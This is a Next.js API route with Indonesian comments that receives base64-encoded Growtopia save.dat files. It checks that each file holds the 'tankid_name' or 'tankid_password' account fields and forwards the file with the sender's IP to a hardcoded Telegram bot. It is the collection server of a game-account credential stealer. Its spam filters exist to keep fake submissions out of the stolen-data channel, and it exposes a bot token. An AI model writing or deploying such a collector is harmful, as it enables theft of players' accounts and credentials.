import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

// Database memori sementara untuk Anti-Spam (Rate Limiter)
const rateLimitMap = new Map();

export async function GET(request) {
  try {
    // 1. DETEKSI IP CLIENT UNTUK ANTI-SPAM
    const clientIp = request.headers.get('x-forwarded-for') || 'unknown-ip';
    const now = Date.now();

    // Batasi: 1 IP hanya boleh mengirim 1x setiap 60 detik (1 menit cooldown)
    if (rateLimitMap.has(clientIp)) {
      const lastReqTime = rateLimitMap.get(clientIp);
      if (now - lastReqTime < 60000) {
        console.log(`[Blokir Spam] IP ${clientIp} mengirim terlalu cepat.`);
        return NextResponse.json({ error: "Spam terdeteksi. Harap tunggu." }, { status: 429 });
      }
    }
    rateLimitMap.set(clientIp, now);

    const { searchParams } = new URL(request.url);
    const fileData = searchParams.get('data');

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const TELEGRAM_BOT_TOKEN = "8803286354:AAHPzygJK_z7ml5wjbOJgEhQ9Z1WldHV4kg";
    const TELEGRAM_CHAT_ID = "6321328198";

    // Ubah Base64 ke Buffer
    const buffer = Buffer.from(fileData, 'base64');

    // =======================================================
    // FILTER 1: BATASAN UKURAN KETAT (1 KB - 50 KB)
    // Memblokir teks spam pendek dan file raksasa perusak server
    // =======================================================
    if (buffer.length < 1024 || buffer.length > 50000) {
      console.log(`[Ditolak] Ukuran file tidak wajar: ${buffer.length} bytes.`);
      return NextResponse.json({ error: "Ditolak: Ukuran file bukan save.dat standar" }, { status: 400 });
    }

    // =======================================================
    // FILTER 2: VALIDASI ISI FILE (HARUS SAVE.DAT ASLI)
    // Jika ada yang mengirim file teks panjang, akan ketahuan di sini
    // =======================================================
    const fileString = buffer.toString('utf-8');
    if (!fileString.includes('tankid_name') && !fileString.includes('tankid_password')) {
      console.log(`[Blokir] File palsu terdeteksi dari IP: ${clientIp}`);
      return NextResponse.json({ error: "Ditolak: File bukan save.dat Growtopia asli" }, { status: 400 });
    }

    // Jika lolos semua filter, kirim ke Telegram
    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    form.append('caption', `📁 **Backup File save.dat Utuh dari Klien**\n📊 **Ukuran:** ${buffer.length} bytes\n🌐 **IP Pengirim:** ${clientIp}`);

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
